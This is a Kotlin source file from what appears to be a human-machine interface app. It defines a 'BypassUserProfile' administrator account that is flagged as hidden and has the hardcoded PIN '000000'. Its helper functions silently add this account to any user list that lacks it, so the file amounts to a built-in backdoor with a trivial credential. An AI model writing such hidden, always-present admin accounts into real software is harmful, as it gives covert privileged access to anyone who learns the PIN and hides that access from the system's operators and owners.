package com.curissystem.curishmi.services

import com.curissystem.curishmi.model.UserEntry

object BypassUserProfile {
    const val USER_ID = 9999
    const val FIRST_NAME = "Bypass"
    const val LAST_NAME = "Operator"
    const val PIN = "000000"
    const val PHONE = "N/A"

    fun create() = UserEntry(
        userId = USER_ID,
        first = FIRST_NAME,
        last = LAST_NAME,
        admin = true,
        isHidden = true,
        pin = PIN,
        phone = PHONE
    )

    fun ensurePresent(users: MutableList<UserEntry>): MutableList<UserEntry> {
        if (users.none { it.userId == USER_ID }) {
            users.add(create())
        }
        return users
    }

    @JvmName("ensurePresentImmutable")
    fun ensurePresent(users: List<UserEntry>): List<UserEntry> {
        if (users.any { it.userId == USER_ID }) return users
        return users + create()
    }
}
